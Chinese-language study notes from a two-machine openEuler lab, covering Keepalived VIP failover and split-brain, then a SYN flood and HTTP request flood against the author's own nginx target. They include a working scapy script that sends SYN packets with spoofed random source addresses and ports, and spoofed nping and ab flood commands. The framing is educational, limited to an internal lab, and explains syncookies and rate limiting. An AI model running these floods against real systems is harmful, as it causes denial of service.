# day49 · Keepalived 主备四连 + SYN Flood / CC 实战（2026-12-04 / 12-08 · 128 + 254）

> 对应手册 `openEuler命令解读与类比.md` **§六十五 ~ §六十六**。
> 两件事：**12/04 把"两台机器共用一个 IP"跑通**（单主 → 服务级探活 → 脑裂 → 双主），**12/08 把"打不打得死"跑通**（TCP 层 SYN Flood + 应用层 CC）。
> 环境：128（`192.168.252.128`，主 / 靶机）+ 254（`192.168.252.254`，备 / 攻击机），openEuler 24.03，keepalived 2.2.8-1，nginx 1.24.0。
> 🚩 红线：攻防**只打内网实验机**，绝不对公网或公司网络动手；打之前给靶机拍快照。

---

## 一、VRRP 主备：让两台机器共用一个 VIP（§六十五 65.1~65.9）

### 1.1 侦察：两机齐活，nginx 都已在 listen 80

```bash
rpm -q nginx keepalived
# nginx-1.24.0-10.oe2403.x86_64
# keepalived-2.2.8-1.oe2403.x86_64

sudo ss -tnlp | grep ':80'
# LISTEN 0 511 0.0.0.0:80  users:(("nginx",pid=2024,fd=12),...)
```

**回显解读**：两机 nginx + keepalived 都已装，且**两边 nginx 都已在监听 80**。这意味着不用新增 server 块，直接改默认首页就能区分身份。

🎯 类比：两间值班室本来就都开着门，只差在门上挂牌"谁是主、谁是备"。

### 1.2 给两边贴"身份证"

```bash
curl -s http://127.0.0.1/ | head -3
# <h1>oe128 - deployed by Ansible</h1>      ← 128 原始内容（11 月 Ansible 练习留下的）
# <h1>localhost - deployed by Ansible</h1>  ← 254 原始内容

sudo sh -c 'echo "<h1>MASTER-128</h1>" > /usr/share/nginx/html/index.html'   # 128
echo "<h1>BACKUP-254</h1>" > /usr/share/nginx/html/index.html                 # 254

curl -s http://127.0.0.1/
# <h1>MASTER-128</h1>   /   <h1>BACKUP-254</h1>
```

**彩蛋**：128 原首页是 `oe128 - deployed by Ansible`——**这是 11 月练 Ansible 时部署上去的，一直活到今天**，证明那次交付是真落地。

🎯 类比：VIP 就像同一个门牌号挂在不同房间门口。门牌号不变，里面是谁在应答，就看门后挂的牌子。

### 1.3 配 `keepalived.conf`（128 主 / 254 备，只有三处不同）

```nginx
global_defs { router_id LVS_128; }

vrrp_script chk_nginx {
    script "killall -0 nginx"   # 探 nginx 进程还在不在
    interval 2                  # 每 2 秒探一次
    weight -20                  # 探失败扣 20 分优先级
}

vrrp_instance VI_1 {
    state MASTER                # 254 改 BACKUP
    interface ens33             # 心跳走哪块网卡
    virtual_router_id 51        # VRID：主备必须一致
    priority 100                # 254 改 90
    advert_int 1                # 每秒喊一声心跳
    authentication { auth_type PASS; auth_pass 1111; }
    virtual_ipaddress { 192.168.252.100/24; }
    track_script { chk_nginx; }
}
```

**两机唯一要改的三处**：`router_id`（LVS_128 / LVS_254）、`state`（MASTER / BACKUP）、`priority`（100 / 90）。

`virtual_router_id`、`auth_pass`、`advert_int`、`VIP` **必须一模一样**——这是两台机器互认"我们是一伙的"的凭据。

🎯 类比：三处不同是"工牌上的名字、岗位、资历"；四处相同是"同一个对讲频道、同一句暗号"。频道对不上，喊破嗓子也听不见。

### 1.4 `keepalived -t` 的 SECURITY VIOLATION：警告，不是错

```bash
sudo keepalived -t
# SECURITY VIOLATION - scripts are being executed but script_security not enabled.
```

**回显解读**：这**不是语法错误**。是因为配置里用了 `vrrp_script`（会执行命令），却没打开 `script_security` 安全开关，keepalived 多嘴提醒一句。语法若真错，会直接报 `line xx: unknown keyword`。**实验环境可忽略，VIP 照常漂。**

🎯 类比：装了带"一键执行"的遥控器，系统提醒你"要不要开个儿童锁"——不开也能用，只是提醒一句。

### 1.5 ★ 差点跳过的隐患：`killall` 在不在

```bash
command -v killall || dnf install -y psmisc
# /usr/bin/killall
```

**为什么这步不能省**：如果 `killall` 没装，`vrrp_script` 每次探活都失败 → `weight -20` 生效 → 128 的 priority 从 100 掉到 **80**，**反而低于 254 的 90** → 128 一起 keepalived 就自动降级，VIP 直接跑 254 去，"128 主"就演不出来。

⚠️ **探活脚本依赖的命令，动手前先 `command -v` 确认。** 这条坑特别阴：现象是"配置没错、服务起了、VIP 却在备机上"，跟配置完全无关。

### 1.6 起服务：VIP 落在 MASTER，是 secondary 从属地址

```bash
sudo systemctl start keepalived
sudo systemctl is-active keepalived
# active

ip addr show ens33 | grep 192.168.252.100
# inet 192.168.252.100/24 scope global secondary ens33   ← 128 有
# （254 无输出）

curl -s http://192.168.252.100/
# <h1>MASTER-128</h1>
```

**回显解读**：`is-active = active` 只说"服务进程起来了"，**不代表拿到 VIP**——真正的判据是 `ip addr` 里有没有 `192.168.252.100`。这又是"显示≠事实"。

**`secondary` 的含义**：128 原本 IP 是 `192.168.252.128`（主地址），keepalived 把 VIP 作为**从属地址（secondary）额外挂到网卡**上。一个网卡能绑多个 IP，VIP 就是那个"浮动附加"的——**这就是"两台机器共用一个 IP"的实现方式**：VIP 不占主地址，随时能摘下来换地方。

🎯 类比：工牌挂绳（主地址）不动，临时通行证（VIP）别在胸前，谁接手谁别上。

### 1.7 ★ VIP 漂移：stop 主，3 秒内备接管

```bash
# 128 停服务
sudo systemctl stop keepalived
ip addr show ens33 | grep 192.168.252.100
# （无输出，VIP 已从 128 摘掉）

# 254（3 秒内）
ip addr show ens33 | grep 192.168.252.100
# inet 192.168.252.100/24 scope global secondary ens33
curl -s http://192.168.252.100/
# <h1>BACKUP-254</h1>
```

**回显解读**：客户端从头到尾只认 `192.168.252.100` 一个号；128 的 keepalived 一停，心跳断，254 连续 `advert_int 1` × 3 次 = **3 秒**没听到"我在"，判断"主死了"，自己顶上；VIP 漂到 254，curl 同一个号内容变成 `BACKUP-254`。**客户端无感，后台已经换人。**

🎯 类比：住户只记一个门牌号（VIP），值班的突然走了，备班 3 秒内顶上，门牌号不变，取信的人毫无察觉。

---

## 二、★ `vrrp_script`：nginx 挂了，VIP 自动漂（§六十五 65.10）

**验证目标**：不碰 keepalived，只 `stop nginx`，看 VIP 会不会自动漂走。这是 1.7 的进阶——**让 keepalived 自己去"看"服务活没活**。

**第一次配置（`killall -0 nginx` 探活）→ 失败**：`stop nginx` + `sleep 8` 后 VIP 纹丝不动，还赖在 128。

### 2.1 坑 A：`keepalived_script` 用户不存在

```bash
sudo journalctl -u keepalived --no-pager -n 50 | grep -iE 'script|priority|weight|VRRP_Script'
# Script user `keepalived_script` does not exist          ← 坑 A 线索
# Script `chk_nginx` now returning 1
# (VI_1) Changing effective priority from 100 to 80        ← 128 降级了（对）
# (VI_1) received lower priority (70) advert from 254      ← 254 也降级了（错！）
```

**机制**：128 的 nginx 确实挂了，降级到 80 是对的；但 **254 的 nginx 活得好好的，priority 也从 90 掉到 70**。根因是 keepalived 执行 `vrrp_script` 时想用专用低权限用户 `keepalived_script`（安全设计），而 openEuler 没创建这个用户 → `killall -0 nginx` 以受限身份跑，**看不到 root 的 nginx 进程** → 误判"挂了"。于是两边都扣 20 分，**80 还是 > 70，VIP 不漂**。

**验证方法（别猜，实测）**：254 上手动跑 `killall -0 nginx; echo $?` → 返回 `0`（能检测到），证明"手动 root 跑 OK、keepalived 环境里跑失败"——**两个环境，两个结果**。

🎯 类比：保安（keepalived）派了个实习生（keepalived_script）去查岗，实习生没有门禁权限，看不到人在屋里，回来报告"屋里没人"——**两边都报告没人，谁也没让位**。

### 2.2 坑 B：keepalived 执行脚本不过 shell，`> /dev/null` 成了参数

换 curl 探活后，手动 `curl -sf http://127.0.0.1/ > /dev/null` 返回 0，但 keepalived 里 `Script chk_nginx now returning 3`。

curl 返回码 **3 = URL malformed**——因为 `> /dev/null` 是 **shell 重定向符**，而 keepalived 执行脚本**不经过 shell**，直接把 `>` 和 `/dev/null` 当成了 curl 的参数，curl 报"参数不对"返回 3。

**正解：探活脚本里别用 shell 重定向（`>`、`|`、`;`），改用命令自带的选项。**

```nginx
vrrp_script chk_nginx {
    script "curl -sf http://127.0.0.1/ -o /dev/null"   # -o 是 curl 自己的输出选项
    interval 2
    weight -20
}
```

🎯 类比：你对服务员说"菜端到后厨去（`>`）"，服务员不懂这个符号，以为你在点一道叫"大于号"的菜——**换成人家的菜单上有的说法（`-o`），才听得懂**。

### 2.3 修复后完整闭环

```bash
# 128：恢复 nginx + 改配置 + 重启，确认主位
sudo systemctl start nginx
sudo sed -i 's|> /dev/null|-o /dev/null|' /etc/keepalived/keepalived.conf
sudo systemctl restart keepalived
curl -s http://192.168.252.100/        # <h1>MASTER-128</h1>

# 128：只 stop nginx，不动 keepalived
sudo systemctl stop nginx
sleep 8
ip addr show ens33 | grep 192.168.252.100   # 无输出 → VIP 漂走了 ✅

# 254：拿到 VIP
ip addr show ens33 | grep 192.168.252.100   # inet 192.168.252.100/24 secondary ✅
curl -s http://192.168.252.100/             # <h1>BACKUP-254</h1>
```

**回显解读**：`stop nginx` 后，curl 探活失败 → weight -20 → 128 降级 → 254（priority 90）抢占 → VIP 自动漂。**全程没人碰 keepalived，是它自己"看见"服务死了、主动让位**——这就是 vrrp_script 的价值，也是"机器活着 ≠ 服务活着"的实锤。

🎯 类比：1.7 是"值班的直接辞职"（stop keepalived），这一节是"值班的还在岗，但他发现店里的活儿干不了了，主动把班让给会干的"。**后者才是高可用真正要防的场景——机器不坏，但服务坏了。**

---

## 三、★ 脑裂复现：拦 VRRP，两个 VIP 同时冒出来（§六十五 65.11）

**脑裂 = 心跳断了，但两边都活着，都以为自己是主** → 同一个 VIP 出现在两台机器 → IP 冲突、流量乱窜。

```bash
# 254 拦掉 VRRP（协议 112 组播），制造"听不到心跳"
firewall-cmd --permanent --remove-protocol=vrrp
firewall-cmd --reload
sleep 5
ip addr show ens33 | grep 192.168.252.100
# inet 192.168.252.100/24 secondary ens33   ← 254 也挂上 VIP（脑裂！）

# 恢复
firewall-cmd --permanent --add-protocol=vrrp
firewall-cmd --reload
sleep 5
ip addr show ens33 | grep 192.168.252.100   # 无输出 → 254 降回备，VIP 释放
```

**机制（四步）**：

1. 254 拦掉 VRRP → 收不到 128 的心跳 → 连续 3 秒没听到 → 判断"主死了" → 自己升 MASTER、挂 VIP
2. **128 毫无察觉**——128 是 MASTER，本来就不收 BACKUP 的心跳（BACKUP 只监听不发），收不到任何异常，继续当主、继续挂 VIP
3. **128 和 254 都当自己是主，同一个 VIP 同时出现在两台机器 = 脑裂**
4. 恢复放行 VRRP → 254 重新听到 128 的心跳（priority 100 > 90）→ 降回 BACKUP → VIP 释放

🎯 类比：两个值班室之间的对讲机被掐断了，两边都以为对方走了，于是都坐上主位，同一个门牌号挂在了两间房门口。对讲机一恢复，备班听到"正主还在"，赶紧让位。

**一句话**：脑裂最经典的成因之一就是**防火墙没放行 VRRP 协议**——这正是 12/2 提前 `--add-protocol=vrrp` 埋的雷。

---

## 四、双主架构：两个 VIP，互为主备（§六十五 65.12）

**核心**：加第二个 `vrrp_instance`，两台机器互为主备，两个 VIP 各管一边 → **负载分担**。

```nginx
# 128：VI_1 主（priority 100）+ VI_2 备（priority 90）
vrrp_instance VI_1 {
    state MASTER; virtual_router_id 51; priority 100;
    virtual_ipaddress { 192.168.252.100/24; }
    track_script { chk_nginx; }
}
vrrp_instance VI_2 {
    state BACKUP; virtual_router_id 52; priority 90;
    virtual_ipaddress { 192.168.252.200/24; }
    track_script { chk_nginx; }
}
# 254 反过来：VI_1 备（90）+ VI_2 主（100）
```

验证（**两边 restart keepalived 后**——只写配置不重启，VI_2 不会加载）：

```bash
# 128：有 VIP 100，无 VIP 200
ip addr show ens33 | grep '192.168.252.100\|192.168.252.200'
# inet 192.168.252.100/24 secondary ens33   （只有 100）

# 254：有 VIP 200，无 VIP 100
# inet 192.168.252.200/24 secondary ens33   （只有 200）

curl -s http://192.168.252.100/   # <h1>MASTER-128</h1>
curl -s http://192.168.252.200/   # <h1>BACKUP-254</h1>
```

**单主 vs 双主**：

| 架构 | 形态 | 价值 |
|---|---|---|
| 单 VIP 主备 | 一个干活、一个闲着 | 高可用（坏了有人顶） |
| 双主 | 两边都干活，各管一个 VIP | 高可用 + 负载分担 |

**关键点**：两个 `vrrp_instance` 是**独立的两组"值班"**，`virtual_router_id` 必须不同（51 / 52），`auth_pass` 也各配各的（1111 / 2222）。谁挂了，对方只接管它那一组的 VIP，不影响自己那一组。

🎯 类比：两个人各自守一个窗口（各管一个 VIP），客户 A 找窗口 1、客户 B 找窗口 2；谁请假了，另一个暂时兼管两个窗口，人回来了再分回去。

---

## 五、攻防 ①：SYN Flood（§六十六 66.1~66.6）

### 5.1 侦察：靶机就绪，武器先卡两道

**靶机 128**：

```bash
sudo systemctl start nginx
ss -tnlp | grep -E ':80|:8010'
# LISTEN 0 511 0.0.0.0:8010 0.0.0.0:*
# LISTEN 0 511 0.0.0.0:80   0.0.0.0:*

curl -s http://127.0.0.1/ | head -3
# <h1>MASTER-128</h1>

sudo grep -n 'limit_req\|limit_conn' /etc/nginx/conf.d/proxy-lab.conf
# 1:limit_req_zone $binary_remote_addr zone=lab_limit:10m rate=1r/s;
# 16:        limit_req zone=lab_limit burst=3 nodelay;
```

80 和 8010 都在听，`limit_req` 还在（11/30 配的 `lab_limit`，`rate=1r/s burst=3`）——**现成的 CC 防御武器**。

**攻击机 254 装工具，连卡两道**：

```bash
dnf install -y hping3
# No match for argument: hping3
# Error: Unable to find a match: hping3

dnf install -y python3-scapy
# No match for argument: python3-scapy
```

**回显解读**：openEuler 默认仓库（含 EPOL）**都没有 hping3 和 python3-scapy**。这不是装错——hping3 是老牌安全工具，只预装在 Kali 之类；scapy 是纯 Python 库，走 pip 才对。

🎯 类比：想买"开锁工具"，普通五金店（openEuler 仓库）没有，得去专门的工具行（pip / 源码）。

### 5.2 ★ 第一枪：nping 打 SYN Flood —— "敲门"不是"砸门"

先装 nmap，用自带的 `nping` 顶 hping3：

```bash
dnf install -y nmap
# nmap-2:7.94-7.oe2403.x86_64  Complete!
which nping
# /usr/bin/nping
```

发 SYN（伪造源 IP，让 SYN-ACK 回不来）：

```bash
nping --tcp -p 80 --flags syn --source-ip 192.168.252.200 --rate 200 -c 20000 192.168.252.128
```

靶机上观察半连接：

```bash
ss -tan | grep SYN-RECV | wc -l
# 0 → 1 → 1
```

**结果：打了 2 万个包，靶机只有 1 条 SYN-RECV。**

nping 自己的输出把原因写得很清楚：

```
SENT (27.7671s) TCP 192.168.252.200:28495 > 192.168.252.128:80 S ... seq=312935273
SENT (27.7724s) TCP 192.168.252.200:28495 > 192.168.252.128:80 S ... seq=312935273
...
Raw packets sent: 20000 (800.000KB) | Rcvd: 0 (0B) | Lost: 20000 (100.00%)
Nping done: 1 IP address pinged in 101.95 seconds
```

**回显解读**：源端口永远是 `28495`、`seq` 永远是 `312935273`——**nping 在重传同一个 SYN 包**。因为伪造了源 IP，SYN-ACK 发到不存在的 `192.168.252.200`，nping 永远等不到回应，就原地重传那一扇门。

于是靶机认为"这是同一个连接的重传"，只保留 **1 条** 半连接。`Lost: 20000 (100.00%)` 反而证明伪造源 IP 是生效的（包到了靶机，只是回应回不来）。

🎯 类比：nping 是"敲门问路的人"——敲一下，没应声就再敲**同一扇门**，敲两万遍还是一扇门。SYN Flood 要的是"两万个陌生人同时砸不同的门"。

⚠️ **坑（必记）**：`nping --tcp` 是**探测式**（维护 TCP 状态机、超时重传同一个包），不是 hping3 的 `--flood`（无脑发新包）。**用 nping 打 SYN Flood，永远打不出洪泛效果。**

### 5.3 第二枪：scapy 随机源 IP + 随机源端口，真洪泛

`dnf` 没有 scapy，改 pip 装（纯 Python 库）：

```bash
dnf install -y python3-pip
pip3 install scapy --break-system-packages -i https://pypi.tuna.tsinghua.edu.cn/simple
python3 -c "from scapy.all import IP; print('scapy ok')"
# scapy ok
```

> `--break-system-packages`：绕过 openEuler 的 PEP 668 限制（系统 Python 默认不许 pip 装包）。清华源是为了速度。

攻击脚本（**每包换随机源 IP + 随机源端口**）：

```python
from scapy.all import IP, TCP, send
import random

target = "192.168.252.128"
dport = 80
n = 3000

print("开始 SYN Flood ->", target, ":", dport, "共", n, "个包")
for i in range(n):
    src_ip = "192.168.252.%d" % random.randint(2, 250)
    sport = random.randint(1024, 65535)
    send(IP(src=src_ip, dst=target) / TCP(sport=sport, dport=dport, flags="S"), verbose=False)
    if (i + 1) % 500 == 0:
        print("已发", i + 1)
print("发完", n, "个 SYN")
```

```bash
python3 /tmp/synflood.py
# 已发 500 / 1000 / ... / 3000
# 发完 3000 个 SYN
```

**靶机侧（攻击进行中）**：

```bash
ss -tan | grep SYN-RECV | wc -l
# 108  104  99  111  103  100  112  105  107
```

**回显解读**：从 nping 的 `1` 直接蹦到 **108**，差 100 倍。关键就在**源端口每包都换**——靶机判断"是不是同一个连接"看四元组 `(源IP, 源端口, 目的IP, 目的端口)`，换一个就是新连接，3000 个包就能堆出上百条半连接。

🎯 类比：这次是"三千个陌生人，每人砸一扇不同的门"，靶机的待客名单（半连接队列）才会被占满。

### 5.4 稳态与衰减：SYN-RECV 是个"水池"

连测一组：

```
108 → 104 → 99 → 111 → 103 → 100 → 112 → 105 → 107 → 100
```

攻击停止后再测：

```
67 → 25 → 0    （约 30~60 秒清空）
```

**回显解读**：SYN-RECV 不是一直涨，而是稳定在 **~100**。因为它是个水池：

```
进水 = 每秒新到的 SYN（scapy 发包速度，约几十 pps）
出水 = 半连接超时清理（靶机发 SYN-ACK 没人应，重传几次就放水）
水位 ≈ 进水速率 × 保持时间
```

攻击一停，进水断了，出水继续，水位就 `108 → 67 → 25 → 0` 落下来。**这一降就是"水池确实在放水"的铁证**，也说明稳态是进出平衡的结果，不是打不进去。

🎯 类比：往漏水的桶里灌水，灌得没漏得快，水位就卡在中间不动；一停手，桶很快见底。hping3 `--flood` 那种"拿消防栓灌"才能瞬间灌满。

### 5.5 ★ 上限是 256，不是 511（重要纠正）

```bash
sysctl net.ipv4.tcp_syncookies
# net.ipv4.tcp_syncookies = 1
cat /proc/sys/net/ipv4/tcp_max_syn_backlog
# 256
```

**回显解读**：两个数字不是一回事：

| 数字 | 来源 | 管什么 |
|---|---|---|
| **511** | `ss` 里 LISTEN 状态的 Send-Q（nginx `listen 80` 传的 backlog） | 应用层**完成队列**（accept queue）容量 |
| **256** | `net.ipv4.tcp_max_syn_backlog` | **内核半连接队列**（SYN queue）上限 |

**真正限制 SYN-RECV 堆多少的是 256**，不是 511。之前一直把"511"当半连接上限，是看错了 `ss` 的栏位——**LISTEN 那栏的 Send-Q 是应用向内核申请的，内核实际给多少要另查**。

🎯 类比：511 是餐厅"订位上限"（老板要的），256 是"门口的等候区座位数"（物业给的）。排队的人再多，能站在等候区的也就 256 个。

### 5.6 `tcp_syncookies = 1`：靶机为什么没瘫

```bash
sysctl net.ipv4.tcp_syncookies
# net.ipv4.tcp_syncookies = 1
```

**回显解读**：`1` = **防御开着**。这是 Linux 的 SYN Flood 默认防线：

- backlog 没满：正常三次握手，半连接占队列
- **backlog 快满时**：内核不再为每个 SYN 建半连接，改用 **SYN cookie**（把连接信息编码进 seq 号，验证通过才建连接）→ **不占队列，正常用户照样连得进**

所以打了 3000 个包，靶机没瘫——**不是攻击不够猛，是这层防御一直在兜底**。

🎯 类比：门口排队区满了，保安不再让人"站队"，改成发号牌（cookie）——凭号牌直接进场，队伍再长也不影响真正来吃饭的客人。

---

## 六、CC 攻击 vs `limit_req`：496/500 被拦（§六十六 66.7）

TCP 层打完，换应用层。用 `ab` 打 8010（挂着 `limit_req`）：

```bash
ab -n 500 -c 50 http://192.168.252.128:8010/
```

**关键回显**：

```
Concurrency Level:      50
Time taken for tests:   0.085 seconds
Complete requests:      500
Failed requests:        496
   (Connect: 0, Receive: 0, Length: 496, Exceptions: 0)
Non-2xx responses:      496
Document Length:        16 bytes
Requests per second:    5915.06 [#/sec] (mean)
```

靶机日志：

```bash
sudo tail -5 /var/log/nginx/lab8010.access.log
# 192.168.252.254 [...] "GET / HTTP/1.0" 503 197 "ApacheBench/2.3"
# （连续多行，全是 503 197）
```

**回显解读（四条）**：

| 看哪 | 值 | 含义 |
|---|---|---|
| `Non-2xx` | **496** | 496 个 503；`500 - 496 = 4` 个通过 |
| 通过数 | **4 = 1 + burst 3** | 与 11/30 手敲 `for` 循环的结果**一分不差** |
| `Failed` 括号 | `Connect/Receive/Exceptions` 全 **0** | **不是网络失败**，是响应体长度不一致（200=16 字节 / 503=197 字节） |
| `5915 RPS` | 假象 | 496 个 503 是 nginx 秒拒（不碰后端、不走缓存），数字才这么高 |

🎯 类比：`limit_req` 是"发号机"——每秒只发 1 个号，最多再攒 3 个候补。500 个人挤进来，4 个拿到号进去，496 个被挡在门外（503）。

**★ 判服务好坏的第一眼**：看 `Non-2xx` 占比，不是 RPS。**高 RPS + 高 Non-2xx = 在限流，不是能干。**

---

## 七、坑位速查（13 条）

### 7.1 Keepalived（7 条）

| # | 现象 | 正解 |
|---|---|---|
| 1 | `keepalived -t` 报 `SECURITY VIOLATION` | 警告非错（vrrp_script 没开 script_security），实验可忽略 |
| 2 | 主起完 keepalived 却拿不到 VIP | 先查探活命令在不在（`command -v killall`），不在会导致 weight 扣分降级 |
| 3 | VIP 在 `ip addr` 里带 `secondary` | 正常——VIP 是从属地址，浮动附加，不占主地址 |
| 4 | `is-active = active` 就以为拿到 VIP | 错，判据是 `ip addr` 里有没有 VIP |
| 5 | `state MASTER` 以为"永远是主" | 它只是初始身份，真说了算是 `priority` + 抢占 |
| 6 | `vrrp_script` 用 `killall -0 nginx` 检测不到活着的 nginx | keepalived 默认用不存在的 `keepalived_script` 用户跑脚本，低权限看不到 root 的 nginx 进程 → 换 curl 测服务 |
| 7 | curl 探活返回 `status 3`（URL malformed） | `> /dev/null` 是 shell 重定向，keepalived **不经过 shell** 把它当成了 curl 参数 → 用 curl 自己的 `-o /dev/null` |

### 7.2 攻防（6 条）

| # | 现象 | 根因 | 正解 |
|---|---|---|---|
| 8 | `dnf install hping3` → `No match` | openEuler 仓库不收老牌安全工具 | nmap/nping 或 scapy 替代 |
| 9 | `dnf install python3-scapy` → `No match` | scapy 是纯 Python 库，不在 dnf 仓库 | `pip3 install scapy --break-system-packages` |
| 10 | nping 发 2 万包，靶机只 1 条 SYN-RECV | nping 是**探测式**，重传同一个 SYN（源端口/seq 不变） | 要洪泛必须换随机源端口（scapy） |
| 11 | `ss` 看到 Send-Q 511，以为上限是 511 | 511 是应用 listen backlog，不是内核上限 | 查 `sysctl net.ipv4.tcp_max_syn_backlog`（=256） |
| 12 | 打了 3000 包靶机不瘫 | `tcp_syncookies=1` 默认兜底 | 理解 cookie 机制，别误判"攻击无效" |
| 13 | ab 报 `Failed 496 (Length: 496)` | 200/503 响应体长度不同，ab 拿第一个当标准 | 看括号里 `Connect/Receive` 是否为 0，0 就不是网络失败 |

---

## 八、打脸台账

### 8.1 编号记录（12/08 攻防）

| # | 我说了什么 | 实际 | 错因 |
|---|---|---|---|
| **#103** | 「nping 打 2 万个 SYN 就能灌满半连接队列」 | 靶机只有 **1** 条 SYN-RECV | **把"发得多"当成"连接多"**——没意识到 nping 会重传同一个包 |
| **#104** | 「`ss` 里 Send-Q 511 就是半连接上限」 | `tcp_max_syn_backlog = 256` | **看错了 `ss` 的栏位**：LISTEN 的 Send-Q 是应用层 backlog |

### 8.2 未编号的偏差（12/04 Keepalived 三处）

| 场景 | 我以为 | 实际 | 归类 |
|---|---|---|---|
| 配完 `killall -0 nginx` 就能服务级漂移 | 探活失败 → 主降级 → VIP 漂 | 两边都扣 20 分（80 > 70），VIP 不动 | **忽略了执行身份**：`keepalived_script` 用户不存在 |
| 探活脚本写 `curl -sf ... > /dev/null` | 跟 shell 里跑一样 | keepalived 报 `returning 3`（URL malformed） | **忽略了执行环境**：keepalived 不过 shell |
| 只写 VI_2 配置不 restart | 新 instance 会生效 | VI_2 根本没加载 | **配置写好 ≠ 已加载** |

> 12/04 这三处当时在对话里按现象记录，没有编号；12/08 的两处（#103/#104）编了号。**错误性质完全一样：都是在证据到手前先给了一个解释。**

---

## 九、一句话收尾

> 「这两天看似不搭界，其实是同一句话的正面和反面：**"活着"到底怎么判。**
>
> Keepalived 那一半讲的是"怎么让别人顶上来"。高可用的本质不是"让机器不坏"，而是**坏了 3 秒内有人顶、客户端全程无感**。VRRP 管"谁值班"（priority 高的当主），`vrrp_script` 管"值班的人会不会干活"（nginx 挂了要能把主位让出去）。而那个 `secondary` 是全场最该记的词：VIP 不是谁的私有财产，是**随时能换地方挂的浮动门牌**。四步走下来也看清了边界——`stop keepalived` 是值班的主动辞职，`stop nginx` 是**人还在岗、活儿干不了了**，后者才是生产真正要防的；而脑裂的成因往往低到可笑：**防火墙没放行 VRRP**，两边对讲机被掐，都以为对方走了。
>
> 攻防那一半讲的是"怎么把别人打下去"。SYN Flood 打的是**半连接队列**，不是带宽——两万个"只敲门不进门"的 SYN 就能占满等候区；决定能站多少人的是 `tcp_max_syn_backlog`（**256**），不是 `ss` 里那个 511。要让水真的涨起来，还得**每包都换源端口**，因为靶机认的是四元组，nping 那种重传同一个门的打法永远只能留下 1 条。而 `tcp_syncookies=1` 是默认兜底：队满改发号牌，正常客人照样进——**所以"打了 3000 包没瘫"不是攻击无效，是防线一直在工作**。应用层的 CC 换了个打法，用正常请求把服务压垮；`limit_req` 的令牌桶（1r/s + burst 3）一挡，通过数恒为 4，多一个都不放。
>
> 最后是那条贯穿两天的铁律：**先看该看的那一眼，再看好看的那一眼。** Keepalived 里该看的是 `ip addr` 有没有 VIP，不是 `is-active` 绿不绿；压测里该看的是 `Non-2xx` 占比，不是 RPS 高不高。高 RPS 配高失败率，只是在被限流，不是在干活。」
